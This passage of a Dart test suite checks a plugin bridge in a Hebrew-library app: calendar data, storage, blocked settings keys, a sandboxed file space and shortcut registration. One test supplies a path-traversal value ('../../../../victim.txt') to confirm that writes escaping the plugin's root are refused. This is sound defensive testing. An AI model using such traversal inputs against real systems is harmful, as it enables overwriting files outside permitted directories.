import 'dart:async';

import 'package:otzaria/search/models/search_engine_types.dart';

import 'dart:convert';
import 'dart:typed_data';
import 'dart:io';
// קידומת ל-Link של dart:io כי models/links.dart מגדיר Link משלו שמסתיר אותו.
import 'dart:io' as io show Link;

import 'package:archive/archive_io.dart';
import 'package:flutter_inappwebview/flutter_inappwebview.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:flutter_bloc/flutter_bloc.dart';
import 'package:package_info_plus/package_info_plus.dart';
import 'package:otzaria/settings/engine/app_settings_store.dart';
import 'package:otzaria/settings/services/per_book_settings_service.dart';
import 'package:http/http.dart' as http;
import 'package:http/testing.dart';
import 'package:kosher_dart/kosher_dart.dart';
import 'package:otzaria_report_contract/otzaria_report_contract.dart';
import 'package:path/path.dart' as p;
import 'package:mockito/mockito.dart';
import 'package:otzaria/book_protection/models/book_protection.dart';
import 'package:otzaria/core/app_paths.dart';
import 'package:otzaria/core/connectivity_status_service.dart';
import 'package:otzaria/core/windowing/app_window_keys.dart';
import 'package:otzaria/data/data_providers/book_composite_key.dart';
import 'package:otzaria/data/data_providers/library_provider.dart';
import 'package:otzaria/data/data_providers/library_provider_manager.dart';
import 'package:otzaria/data/repository/data_repository.dart';
import 'package:otzaria/divine_names/models/divine_name_spans.dart';
import 'package:otzaria/divine_names/repository/divine_names_repository.dart';
import 'package:otzaria/library/hidden/hidden_library_selection.dart';
import 'package:otzaria/library/hidden/hidden_library_store.dart';
import 'package:otzaria/library/models/library.dart';
import 'package:otzaria/models/book_listing.dart';
import 'package:otzaria/models/book_source.dart';
import 'package:otzaria/models/books.dart';
import 'package:otzaria/models/links.dart';
import 'package:otzaria/migration/models/alt_toc_structure.dart';
import 'package:otzaria/plugins/plugin_constants.dart';
import 'package:otzaria/data/repository/text_book_repository.dart';
import 'package:otzaria/plugins/services/plugin_lazy_activation_service.dart';
import 'package:otzaria/plugins/services/plugin_divine_names_filter.dart';
import 'package:otzaria/plugins/services/plugin_book_content_gate.dart';
import 'package:otzaria/history/bloc/history_bloc.dart';
import 'package:otzaria/history/bloc/history_state.dart';
import 'package:otzaria/navigation/bloc/navigation_bloc.dart';
import 'package:otzaria/navigation/bloc/navigation_state.dart';
import 'package:otzaria/personal_notes/repository/personal_notes_repository.dart';
import 'package:otzaria/plugins/bridge/plugin_bridge_adapter.dart';
import 'package:otzaria/plugins/bridge/plugin_bridge_handler.dart';
import 'package:otzaria/plugins/bridge/plugin_reference_resolver.dart';
import 'package:otzaria/plugins/models/installed_plugin.dart';
import 'package:otzaria/plugins/models/plugin_manifest.dart';
import 'package:otzaria/plugins/models/plugin_permission_grant.dart';
import 'package:otzaria/plugins/models/plugin_valid_permissions.dart';
import 'package:otzaria/plugins/repository/plugin_registry_repository.dart';
import 'package:otzaria/plugins/services/context_menu_registry.dart';
import 'package:otzaria/plugins/services/plugin_condition_evaluator.dart';
import 'package:otzaria/plugins/services/plugin_shortcut_registry.dart';
import 'package:otzaria/plugins/services/plugin_toolbar_registry.dart';
import 'package:otzaria/plugins/services/plugin_text_reader_registry.dart';
import 'package:otzaria/plugins/models/plugin_book_identity.dart';
import 'package:otzaria/plugins/services/plugin_network_access_resolver.dart';
import 'package:otzaria/plugins/services/plugin_page_launcher.dart';
import 'package:otzaria/plugins/services/plugin_runtime_dispatcher.dart';
import 'package:otzaria/plugins/services/plugin_webview_runtime.dart';
import 'package:otzaria/plugins/services/plugin_file_download_service.dart';
import 'package:otzaria/plugins/services/plugin_fs_service.dart';
import 'package:otzaria/plugins/services/plugin_file_server.dart';
import 'package:otzaria/plugins/services/plugin_network_fetch_service.dart';
import 'package:otzaria/core/user_state/pending_report_store.dart';
import 'package:otzaria/core/user_state/user_state_database.dart';
import 'package:otzaria/plugins/services/plugin_report_service.dart';
import 'package:otzaria/plugins/utils/reader_location_resolver.dart';
import 'package:otzaria/search/models/search_configuration.dart';
import 'package:otzaria/search/search_defaults.dart';
import 'package:otzaria/search/search_engine_gateway.dart'
    show SearchCountProgress;
import 'package:otzaria/search/search_repository.dart';
import 'package:otzaria/search/utils/facet_helper.dart';
import 'package:otzaria/settings/engine/settings_repository.dart';
import 'package:otzaria/tabs/bloc/tabs_bloc.dart';
import 'package:otzaria/tabs/bloc/tabs_event.dart';
import 'package:otzaria/tabs/bloc/tabs_state.dart';
import 'package:otzaria/tabs/models/combined_tab.dart';
import 'package:otzaria/tabs/models/pdf_tab.dart';
import 'package:otzaria/tabs/models/text_tab.dart';
import 'package:otzaria/tabs/tabs_repository.dart';
import 'package:otzaria/text_book/bloc/text_book_state.dart';
import 'package:otzaria/text_display/text_display_exports.dart';
import 'package:otzaria/tools/calendar/bloc/calendar_cubit.dart';
import 'package:otzaria/utils/navigation/book_open_coordinator.dart';
import 'package:otzaria/workspaces/bloc/workspace_bloc.dart';
import 'package:otzaria/tabs/models/searching_tab.dart';
import 'package:otzaria/plugins/services/plugin_trusted_link_targets.dart';
import 'package:otzaria/tabs/models/tab.dart';
import 'package:otzaria/tabs/models/tool_tab.dart';
import 'package:otzaria/utils/file/private_work_directory.dart';

// ignore: depend_on_referenced_packages
import 'package:url_launcher_platform_interface/link.dart';
// ignore: depend_on_referenced_packages
import 'package:url_launcher_platform_interface/url_launcher_platform_interface.dart';

import '../../support/search_engine_test_init.dart';
import '../../test_helpers/dst_days.dart';
import '../../test_helpers/memory_cache_provider.dart';

class _MockHistoryBloc extends Mock implements HistoryBloc {}

class _StubTabsBloc extends Mock implements TabsBloc {
  TabsState currentState = TabsState.initial();

  @override
  TabsState get state => currentState;
}

class _ReaderTabsRepository extends TabsRepository {
  @override
  Future<void> saveTabs(List<OpenedTab> tabs, int currentTabIndex) async {}

  @override
  Future<void> saveCurrentTabIndex(
    List<OpenedTab> tabs,
    int currentTabIndex,
  ) async {}
}

/// לוכד את ה-events ששולח ה-bridge אל TabsBloc (בעיקר AddTab) כדי שנוכל
/// לבחון את הטאב שנפתח על ידי `reader.openSearchTab`.
class _CapturingTabsBloc extends Cubit<TabsState> implements TabsBloc {
  _CapturingTabsBloc() : super(const TabsState(tabs: [], currentTabIndex: 0));

  final List<TabsEvent> captured = [];

  @override
  void add(TabsEvent event) {
    captured.add(event);
  }

  @override
  dynamic noSuchMethod(Invocation invocation) => super.noSuchMethod(invocation);
}

class _MockNavigationBloc extends Mock implements NavigationBloc {}

class _ReaderNavigationBloc extends _MockNavigationBloc {
  @override
  NavigationState get state => NavigationState.initial(true);
}

class _StubCalendarCubit extends Mock implements CalendarCubit {
  _StubCalendarCubit(this.currentState);

  CalendarState currentState;

  @override
  CalendarState get state => currentState;
}

class _MockWorkspaceBloc extends Mock implements WorkspaceBloc {}

class _RecordingUrlLauncher extends UrlLauncherPlatform {
  final launched = <String>[];

  @override
  LinkDelegate? get linkDelegate => null;

  @override
  Future<bool> canLaunch(String url) async => true;

  @override
  Future<bool> launchUrl(String url, LaunchOptions options) async {
    launched.add(url);
    return true;
  }
}

class _MockSearchRepository extends Mock implements SearchRepository {}

/// לוכד את פרמטרי `searchTextsStreamWithCounts` ומחזיר stream קבוע —
/// כדי לבדוק את התרגום של `search.query` בלי מנוע חיפוש אמיתי.
class _StubSearchRepository extends SearchRepository {
  Map<String, dynamic>? captured;
  List<SearchStreamUpdate> updates = const [];
  SearchPageResult pageResult = const SearchPageResult(
    totalCount: 0,
    results: [],
    truncated: false,
  );
  int pageCalls = 0;
  int streamWithCountsCalls = 0;
  Stream<SearchStreamUpdate>? streamOverride;
  List<SearchResult> fullTextResults = const [];
  final cancelledSearchIds = <int>[];

  @override
  Future<List<SearchResult>> searchTexts(SearchEngineRequest request) async =>
      fullTextResults;

  void _capture(SearchEngineRequest request) {
    captured = {
      'query': request.query,
      'facets': request.facets,
      'limit': request.limit,
      'offset': request.offset,
      'cancelRequestId': request.cancelRequestId,
      'order': request.order,
      'searchMode': request.searchMode,
      'distance': request.distance,
      'scope': request.scope,
      'grouping': request.grouping,
      'wordMatchMode': request.wordMatchMode,
      'searchOptions': request.searchOptions,
    };
  }

  @override
  Future<SearchPageResult> searchTextsAndCount(
    SearchEngineRequest request,
  ) async {
    pageCalls++;
    _capture(request);
    return pageResult;
  }

  @override
  Stream<SearchStreamUpdate> searchTextsStreamWithCounts(
    SearchEngineRequest request, {
    int chunkSize = 50,
  }) {
    streamWithCountsCalls++;
    _capture(request);
    return streamOverride ?? Stream.fromIterable(updates);
  }

  @override
  Future<void> cancelLexicalSearch(int requestId) async {
    cancelledSearchIds.add(requestId);
  }
}

class _MockPersonalNotesRepository extends Mock
    implements PersonalNotesRepository {}

class _MockBookOpenCoordinator extends Mock implements BookOpenCoordinator {}

class _ReaderHistoryBloc extends _MockHistoryBloc {
  @override
  HistoryState get state => HistoryLoaded([]);
}

class _RecordingReaderCoordinator extends BookOpenCoordinator {
  _RecordingReaderCoordinator(TabsBloc tabsBloc)
    : super(
        tabsBloc: tabsBloc,
        historyBloc: _ReaderHistoryBloc(),
        navigationBloc: _MockNavigationBloc(),
      );
  OpenedTab? opened;
  bool navigate = false;
  @override
  void openTab(
    OpenedTab tab, {
    bool insertAdjacent = false,
    bool navigateToPositionIfReused = false,
    bool reuseOnlyAtSameLocation = false,
    bool matchBookOnly = false,
    bool inSidePane = false,
    bool navigate = true,
    bool captureHistory = true,
    bool applyNewTabPreference = true,
    OpenedTab? targetPane,
  }) {
    opened = tab;
    // הפרמטר navigate מסתיר את השדה באותו שם.
    this.navigate = navigateToPositionIfReused;
  }
}

class _StubPluginRegistryRepository extends PluginRegistryRepository {
  List<PluginPermissionGrant> permissions = [];
  bool? permissionGrant;
  Completer<void>? permissionGate;

  /// מיפוי פר-הרשאה; כשמוגדר, גובר על [permissionGrant].
  Map<String, bool>? permissionGrants;

  // KV in-memory (מפתח: "namespace/key") — מחליף את ה-DB בבדיקות.
  final Map<String, String> kv = {};

  @override
  Future<List<PluginPermissionGrant>> getPluginPermissions(
    String pluginId,
  ) async {
    return permissions;
  }

  @override
  Future<bool?> getPermission(String pluginId, String permission) async {
    await permissionGate?.future;
    if (permissionGrants != null) return permissionGrants![permission];
    return permissionGrant;
  }

  @override
  Future<void> setKV(
    String pluginId,
    String namespace,
    String key,
    String valueJson,
  ) async {
    kv['$namespace/$key'] = valueJson;
  }

  @override
  Future<void> updateKVStringList(
    String pluginId,
    String namespace,
    String key,
    String item, {
    required bool include,
  }) async {
    final storageKey = '$namespace/$key';
    final items = (jsonDecode(kv[storageKey] ?? '[]') as List)
        .whereType<String>()
        .toSet();
    if (include) {
      items.add(item);
    } else {
      items.remove(item);
    }
    kv[storageKey] = jsonEncode(items.toList());
  }

  @override
  Future<String?> getKV(String pluginId, String namespace, String key) async {
    return kv['$namespace/$key'];
  }

  @override
  Future<Map<String, String>> getKVMany(
    String pluginId,
    String namespace,
    Iterable<String> keys,
  ) async {
    final out = <String, String>{};
    for (final key in keys) {
      final value = kv['$namespace/$key'];
      if (value != null) out[key] = value;
    }
    return out;
  }

  @override
  Future<void> removeKV(String pluginId, String namespace, String key) async {
    kv.remove('$namespace/$key');
  }

  /// התוספים ה"מותקנים" — plugin.openOther נבדק מולם.
  List<InstalledPlugin> installed = [];

  List<InstalledPlugin> installedPlugins = [];

  @override
  Future<List<InstalledPlugin>> getAllPlugins() async => [
    ...installed,
    ...installedPlugins,
  ];
}

class _EnabledRegistryRepo extends Fake implements PluginRegistryRepository {
  @override
  Future<bool> getIsEnabled(String pluginId) async => true;
}

/// קולט את ה-JS שהאירוע נמסר בו, לאימות תוכן ה-payload.
class _RecordingWebViewController extends Fake
    implements InAppWebViewController {
  final List<String> jsCalls = [];

  @override
  Future<dynamic> evaluateJavascript({
    required String source,
    ContentWorld? contentWorld,
  }) async {
    jsCalls.add(source);
    return null;
  }
}

InstalledPlugin _buildInstalledPlugin({
  List<String> permissions = const [],
  bool networkEnabled = false,
  List<String> networkAllowlist = const [],
  String pluginId = 'test.plugin',
  bool allowMultipleInstances = false,
}) {
  return InstalledPlugin(
    pluginId: pluginId,
    name: 'Test Plugin',
    version: '1.0.0',
    installPath: '/',
    entrypointPath: 'index.html',
    enabled: true,
    pinned: true,
    manifest: PluginManifest(
      schemaVersion: 1,
      id: pluginId,
      name: 'Test Plugin',
      version: '1.0.0',
      description: '',
      author: '',
      homepage: '',
      entrypoint: 'index.html',
      minAppVersion: '1.0.0',
      sdkVersion: '1.x',
      permissions: permissions,
      networkEnabled: networkEnabled,
      networkAllowlist: networkAllowlist,
      toolTabTitle: 'Test Plugin',
      toolTabOrder: 1,
      defaultPinned: true,
      allowMultipleInstances: allowMultipleInstances,
      publishedDataTypes: const [],
    ),
    installedAt: DateTime(2026),
    updatedAt: DateTime(2026),
  );
}

PluginBridgeDependencies _buildNetworkDeps({TabsBloc? tabsBloc}) {
  return PluginBridgeDependencies(
    historyBloc: _MockHistoryBloc(),
    tabsBloc: tabsBloc ?? _StubTabsBloc(),
    navigationBloc: _MockNavigationBloc(),
    calendarCubit: _StubCalendarCubit(
      _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
    ),
    workspaceBloc: _MockWorkspaceBloc(),
    searchRepository: _MockSearchRepository(),
    personalNotesRepository: _MockPersonalNotesRepository(),
    bookOpenCoordinator: _MockBookOpenCoordinator(),
    themePayloadBuilder: () => <String, dynamic>{},
    showConfirmDialog: ({required title, required content}) async => true,
    showWarningDialog: ({
      required title,
      required content,
      required subtitle,
    }) async => true,
  );
}

/// ברירות מחדל שפויות, כדי שטסט יציין רק את השדה שהוא בודק.
PluginReferenceHit _refHit({
  required String title,
  required int index,
  bool isPdf = false,
  int bookId = 1,
  String reference = '',
  String bookPath = '',
  bool isSourceLine = false,
  BookSource source = BookSource.official,
}) => (
  title: title,
  index: index,
  isPdf: isPdf,
  bookId: bookId,
  reference: reference,
  bookPath: bookPath,
  isSourceLine: isSourceLine,
  source: source,
);

Future<void> _saveDivineNamesPolicy(
  HolyNameDisplay holyName, {
  bool substitute = false,
  HolyNameDisplay? commentaryHolyName,
}) => Settings.setValue<String>(
  SettingsRepository.keyTextDisplayPolicy,
  jsonEncode(
    TextDisplayPolicy(
      general: TextDisplayLayer({
        TextDisplaySlot.root: TextDisplayPatch(
          holyName: holyName,
          divineNames: substitute
              ? DivineNamesDisplay.substitute
              : DivineNamesDisplay.asIs,
        ),
        if (commentaryHolyName != null)
          TextDisplaySlot.commentaryDisplay: TextDisplayPatch(
            holyName: commentaryHolyName,
          ),
      }),
      tanach: TextDisplayLayer.empty,
    ).toJson(),
  ),
);

Future<void> main() async {
  // search.query מנקה את השאילתה דרך sanitizeQuery שמאציל למנוע ה-Rust;
  // הבדיקות שלו מדולגות כשאין build נייטיבי זמין.
  final engineReady = await tryInitSearchEngine();

  setUpAll(() async {
    await Settings.init(cacheProvider: MemoryCacheProvider());
  });

  group('PluginBridgeAdapter.getJewishDate', () {
    late _StubCalendarCubit calendarCubit;
    late _StubTabsBloc tabsBloc;
    late PluginBridgeAdapter adapter;

    setUp(() {
      tabsBloc = _StubTabsBloc();
      calendarCubit = _StubCalendarCubit(
        _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
      );
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['calendar.read']),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: tabsBloc,
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: calendarCubit,
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    test('returns extended jewish date fields for yom tov dates', () async {
      final jewishDate = JewishDate()
        ..setJewishDate(5786, JewishDate.NISSAN, 15);
      final gregorianDate = jewishDate.getGregorianCalendar();
      final state = _buildCalendarState(gregorianDate, inIsrael: true);
      final formatter = HebrewDateFormatter()..hebrewFormat = true;
      final jewishCalendar = JewishCalendar.fromDateTime(gregorianDate)
        ..inIsrael = true;

      calendarCubit.currentState = state;

      final response = await adapter.execute(
        'calendar',
        'getJewishDate',
        {},
      ) as Map<String, dynamic>;

      expect(response['year'], jewishCalendar.getJewishYear());
      expect(response['month'], jewishCalendar.getJewishMonth());
      expect(response['day'], jewishCalendar.getJewishDayOfMonth());
      expect(response['monthName'], formatter.formatMonth(jewishCalendar));
      expect(response['isLeapYear'], jewishCalendar.isJewishLeapYear());
      expect(response['isShabbat'], jewishCalendar.getDayOfWeek() == 7);

      final daf = jewishCalendar.getDafYomiBavli();
      expect(response['dafYomi'], {
        'masechet': daf.getMasechta(),
        'daf': daf.getDaf(),
      });

      final holidays = (response['holidays'] as List<dynamic>)
          .cast<Map<String, String>>();
      expect(
        holidays,
        contains(
          allOf(
            containsPair('kind', 'yomTov'),
            containsPair('text', formatter.formatYomTov(jewishCalendar)),
          ),
        ),
      );
    });

    test(
      'dafYomi matches the known Daf Yomi Bavli cycle (10 Elul 5777 → Sanhedrin 47)',
      () async {
        final jewishDate = JewishDate()
          ..setJewishDate(5777, JewishDate.ELUL, 10);
        final state = _buildCalendarState(
          jewishDate.getGregorianCalendar(),
          inIsrael: true,
        );
        calendarCubit.currentState = state;

        final response = await adapter.execute(
          'calendar',
          'getJewishDate',
          {},
        ) as Map<String, dynamic>;

        expect(response['dafYomi'], {'masechet': 'סנהדרין', 'daf': 47});
      },
    );

    test('dafYomi is null before the first Daf Yomi cycle started', () async {
      final state = _buildCalendarState(DateTime(1900, 1, 1), inIsrael: true);
      calendarCubit.currentState = state;

      final response = await adapter.execute(
        'calendar',
        'getJewishDate',
        {},
      ) as Map<String, dynamic>;

      expect(response['dafYomi'], isNull);
    });

    test(
      'parasha does not depend on the hour on the day clocks fall back',
      skip: noDstSkipReason,
      () async {
        final day = localDayLasting(25)!;
        final shabbat = JewishCalendar.fromDateTime(shabbatOnOrAfter(day))
          ..inIsrael = true;
        final expected = (HebrewDateFormatter()..hebrewFormat = true)
            .formatParsha(
              shabbat,
            );
        Future<Object?> parashaAt(DateTime date) async =>
            (await adapter.execute('calendar', 'getJewishDate', {
              'date': date.toIso8601String(),
            }) as Map<String, dynamic>)['parasha'];
        expect(await parashaAt(atHour(day, 12)), expected);
        expect(await parashaAt(atHour(day, 0, 30)), expected);
      },
    );

    test('returns rosh chodesh entries with correct kind', () async {
      final jewishDate = JewishDate()
        ..setJewishDate(5786, JewishDate.NISSAN, 1);
      final gregorianDate = jewishDate.getGregorianCalendar();
      final state = _buildCalendarState(gregorianDate, inIsrael: true);
      final formatter = HebrewDateFormatter()..hebrewFormat = true;
      final jewishCalendar = JewishCalendar.fromDateTime(gregorianDate)
        ..inIsrael = true;

      calendarCubit.currentState = state;

      final response = await adapter.execute(
        'calendar',
        'getJewishDate',
        {},
      ) as Map<String, dynamic>;
      final holidays = (response['holidays'] as List<dynamic>)
          .cast<Map<String, String>>();

      expect(
        holidays,
        contains(
          allOf(
            containsPair('kind', 'roshChodesh'),
            containsPair('text', formatter.formatRoshChodesh(jewishCalendar)),
          ),
        ),
      );
    });

    test('rejects incomplete location coordinates', () async {
      await expectLater(
        adapter.execute('calendar', 'getDailyTimes', {'lat': 31.7784}),
        throwsA(
          predicate(
            (e) =>
                e.toString().contains('error.invalid_params') &&
                e.toString().contains('Both lat and lng'),
            'message contains error.invalid_params + Both lat and lng',
          ),
        ),
      );
    });

    test('returns the calendar cities for plugins', () async {
      final cities =
          await adapter.execute('calendar', 'getCities', {}) as List<dynamic>;

      expect(
        cities,
        contains(
          allOf(
            containsPair('name', 'ירושלים'),
            containsPair('timezone', 'Asia/Jerusalem'),
            containsPair('inIsrael', true),
          ),
        ),
      );
    });
  });

  test('app.getInfo reports the hotfix as the 4th version part', () async {
    PackageInfo.setMockInitialValues(
      appName: 'Otzaria',
      packageName: 'otzaria',
      version: '0.9.98',
      buildNumber: '99801',
      buildSignature: '',
    );
    final adapter = PluginBridgeAdapter(
      _buildInstalledPlugin(permissions: const ['app.info.read']),
      dependencies: _buildNetworkDeps(),
      pluginRepository: _StubPluginRegistryRepository(),
    );

    final info = await adapter.execute('app', 'getInfo', {}) as Map;

    expect(info['version'], '0.9.98.1');
    expect(info['buildNumber'], '99801');
  });

  test(
    'storage.get מחזיר את ה-JSON השמור כמות שהוא, בלי לפענח (#3380)',
    () async {
      final repo = _StubPluginRegistryRepository();
      final adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['plugin.storage.read']),
        dependencies: _buildNetworkDeps(),
        pluginRepository: repo,
      );
      final stored = jsonEncode({
        'items': [
          for (var i = 0; i < 1000; i++) {'id': i, 'text': 'שורה $i'},
        ],
      });
      repo.kv['$kDefaultStorageNamespace/big'] = stored;

      final result = await adapter.execute('storage', 'get', {'key': 'big'});

      expect(result, isA<JavaScriptHandlerJsonResult>());
      expect(
        identical((result as JavaScriptHandlerJsonResult).json, stored),
        isTrue,
      );
      expect(
        await adapter.execute('storage', 'get', {'key': 'missing'}),
        isNull,
      );
    },
  );

  group('PluginBridgeAdapter.settings.get', () {
    late PluginBridgeAdapter adapter;

    setUp(() {
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const ['settings.read']),
        dependencies: _buildNetworkDeps(),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    test('מחזיר הגדרת תצוגה שאינה חסומה', () async {
      await Settings.setValue<double>(SettingsRepository.keyFontSize, 25);

      final result = await adapter.execute('settings', 'get', {
        'key': SettingsRepository.keyFontSize,
      });

      expect(result, 25);
    });

    test('מפתח חסום מוחזר כ-error.forbidden ולא כ-null', () async {
      await Settings.setValue<String>(
        SettingsRepository.keyHebrewBooksPath,
        '/books/hebrewbooks',
      );

      await expectLater(
        adapter.execute('settings', 'get', {
          'key': SettingsRepository.keyHebrewBooksPath,
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.forbidden'),
          ),
        ),
      );
    });

    test('getMany מדלג על מפתח חסום ומחזיר את המותר', () async {
      await Settings.setValue<double>(SettingsRepository.keyFontSize, 22);
      await Settings.setValue<String>(
        SettingsRepository.keyLibraryPath,
        '/library',
      );

      final result = await adapter.execute('settings', 'getMany', {
        'keys': [
          SettingsRepository.keyFontSize,
          SettingsRepository.keyLibraryPath,
        ],
      }) as Map;

      expect(result[SettingsRepository.keyFontSize], 22);
      expect(result.containsKey(SettingsRepository.keyLibraryPath), isFalse);
    });
  });

  group('PluginBridgeAdapter fs.* — המרחב הפרטי', () {
    late Directory dataRoot;
    late PluginBridgeAdapter adapter;

    setUp(() async {
      dataRoot = await Directory.systemTemp.createTemp('plugin_ws_adapter_');
      AppPaths.debugOverrideDataRootPath(dataRoot.path);
      // ללא הרשאות בכלל — המרחב הפרטי אינו דורש הרשאת manifest.
      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(permissions: const []),
        dependencies: _buildNetworkDeps(),
        pluginRepository: _StubPluginRegistryRepository(),
      );
    });

    tearDown(() async {
      AppPaths.debugOverrideDataRootPath(null);
      if (await dataRoot.exists()) await dataRoot.delete(recursive: true);
    });

    test('כתיבה, stat, listDir וקריאה — סבב שלם', () async {
      final written = await adapter.execute('fs', 'writeFile', {
        'path': 'cache/a.json',
        'content': '{"a":1}',
      }) as Map;
      expect(written['size'], 7);
      expect(written['quotaBytes'], isPositive);

      final stat =
          await adapter.execute('fs', 'stat', {'path': 'cache/a.json'}) as Map;
      expect(stat['exists'], isTrue);
      expect(stat['type'], 'file');

      final listed =
          await adapter.execute('fs', 'listDir', {'path': 'cache'}) as Map;
      expect((listed['entries'] as List).single['name'], 'a.json');

      final read = await adapter.execute('fs', 'readFile', {
        'path': 'cache/a.json',
      }) as Map;
      expect(read['content'], '{"a":1}');
    });

    test('base64 עובר סבב שלם ללא שינוי', () async {
      final bytes = [0, 1, 2, 250, 255];
      await adapter.execute('fs', 'writeFile', {
        'path': 'bin/blob',
        'content': base64Encode(bytes),
        'encoding': 'base64',
      });
      final read = await adapter.execute('fs', 'readFile', {
        'path': 'bin/blob',
        'encoding': 'base64',
      }) as Map;
      expect(base64Decode(read['content'] as String), bytes);
    });

    test('נתיב שיוצא מהשורש נדחה ב-error.forbidden', () async {
      final victim = File(p.join(dataRoot.path, 'victim.txt'))
        ..writeAsStringSync('חשוב');
      await expectLater(
        adapter.execute('fs', 'writeFile', {
          'path': '../../../../victim.txt',
          'content': 'נדרס',
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.forbidden'),
          ),
        ),
      );
      expect(victim.readAsStringSync(), 'חשוב');
    });

    test('deleteEntry idempotent, ו-makeDir יוצר תיקייה', () async {
      expect(await adapter.execute('fs', 'makeDir', {'path': 'x/y'}), isTrue);
      expect(
        await adapter.execute('fs', 'deleteEntry', {
          'path': 'x',
          'recursive': true,
        }),
        isTrue,
      );
      expect(
        await adapter.execute('fs', 'deleteEntry', {'path': 'x'}),
        isFalse,
      );
    });

    test('stat על נתיב שאינו קיים מחזיר exists:false', () async {
      final stat = await adapter.execute('fs', 'stat', {'path': 'nope'}) as Map;
      expect(stat, {'exists': false});
    });

    test('קידוד לא מוכר ותוכן שאינו מחרוזת נדחים', () async {
      await expectLater(
        adapter.execute('fs', 'writeFile', {
          'path': 'a.txt',
          'content': 'x',
          'encoding': 'utf16',
        }),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.invalid_params'),
          ),
        ),
      );
      await expectLater(
        adapter.execute('fs', 'writeFile', {'path': 'a.txt', 'content': 5}),
        throwsA(
          isA<Exception>().having(
            (e) => e.toString(),
            'message',
            contains('error.invalid_params'),
          ),
        ),
      );
    });

    test('המרחב מבודד בין תוספים', () async {
      await adapter.execute('fs', 'writeFile', {
        'path': 'mine.txt',
        'content': 'א',
      });
      final other = PluginBridgeAdapter(
        _buildInstalledPlugin(pluginId: 'other.plugin', permissions: const []),
        dependencies: _buildNetworkDeps(),
        pluginRepository: _StubPluginRegistryRepository(),
      );
      final listed =
          await other.execute('fs', 'listDir', <String, dynamic>{}) as Map;
      expect(listed['entries'], isEmpty);
    });
  });

  group('PluginBridgeAdapter runtime snapshots', () {
    late _StubTabsBloc tabsBloc;
    late _StubPluginRegistryRepository pluginRegistryRepository;
    late PluginBridgeAdapter adapter;

    setUp(() {
      tabsBloc = _StubTabsBloc();
      pluginRegistryRepository = _StubPluginRegistryRepository();

      adapter = PluginBridgeAdapter(
        _buildInstalledPlugin(
          permissions: const ['app.info.read', 'reader.open'],
        ),
        dependencies: PluginBridgeDependencies(
          historyBloc: _MockHistoryBloc(),
          tabsBloc: tabsBloc,
          navigationBloc: _MockNavigationBloc(),
          calendarCubit: _StubCalendarCubit(
            _buildCalendarState(DateTime(2026, 1, 1), inIsrael: true),
          ),
          workspaceBloc: _MockWorkspaceBloc(),
          searchRepository: _MockSearchRepository(),
          personalNotesRepository: _MockPersonalNotesRepository(),
          bookOpenCoordinator: _MockBookOpenCoordinator(),
          themePayloadBuilder: () => <String, dynamic>{},
          showConfirmDialog: ({required title, required content}) async => true,
          showWarningDialog: ({
            required title,
            required content,
            required subtitle,
          }) async => true,
        ),
        pluginRepository: pluginRegistryRepository,
      );
    });

    test(
      'app.getGrantedPermissions returns only granted permissions',
      () async {
        pluginRegistryRepository.permissions = [
          PluginPermissionGrant(
            pluginId: 'test.plugin',
            permission: 'reader.open',
            granted: true,
            grantedAt: DateTime(2026, 1, 1),
          ),
          PluginPermissionGrant(
            pluginId: 'test.plugin',
            permission: 'app.info.read',
            granted: true,
            grantedAt: DateTime(2026, 1, 1),
          ),
          PluginPermissionGrant(
            pluginId: 'test.plugin',
            permission: 'notes.write',
            granted: false,
            grantedAt: DateTime(2026, 1, 1),
          ),
        ];

        final response = await adapter.execute(
          'app',
          'getGrantedPermissions',
          {},
        ) as Map<String, dynamic>;

        // הרשאות הבסיס מצטרפות אוטומטית; notes.write שנשללה אינה מופיעה.
        expect(
          response['permissions'],
          withBaselinePermissions(['app.info.read', 'reader.open']),
        );
      },
    );

    group('app.registerShortcut / unregisterShortcut / updateShortcut', () {
      const pluginId = 'test.plugin';

      tearDown(() => PluginShortcutRegistry.instance.removeAll(pluginId));

      test('registerShortcut רושם קיצור פקודה ב-registry', () async {
        final response = await adapter.execute('app', 'registerShortcut', {
          'id': 'my-command',
          'label': 'הפעלת פקודה',
          'key': 'ctrl+alt+c',
          'command': 'runCommand',
        });

        expect(response, isTrue);
        final shortcut = PluginShortcutRegistry.instance.find(
          pluginId,
          'my-command',
        );
        expect(shortcut, isNotNull);
        expect(shortcut!.command, 'runCommand');
        expect(shortcut.key, 'ctrl+alt+c');
      });

      test('registerShortcut רושם קיצור שקשור לפעולת תפריט ההקשר', () async {
        await adapter.execute('app', 'registerShortcut', {
          'id': 'ctx-action',
          'label': 'פעולת תפריט',
          'contextMenuItemId': 'menu-item-1',
        });

        final shortcut = PluginShortcutRegistry.instance.find(
          pluginId,
          'ctx-action',
        );
        expect(shortcut!.contextMenuItemId, 'menu-item-1');
      });

      test('updateShortcut משנה את הקיצור', () async {
        await adapter.execute('app', 'registerShortcut', {
          'id': 's',
          'label': 'קיצור',
          'key': 'ctrl+alt+x',
          'command': 'x',
        });
        await adapter.execute('app', 'updateShortcut', {
          'id': 's',
          'patch': {'key': 'ctrl+alt+y'},
        });

        expect(
          PluginShortcutRegistry.instance.find(pluginId, 's')!.key,
          'ctrl+alt+y',
        );
      });

      test('unregisterShortcut מסיר את הקיצור', () async {
        await adapter.execute('app', 'registerShortcut', {
          'id': 's',
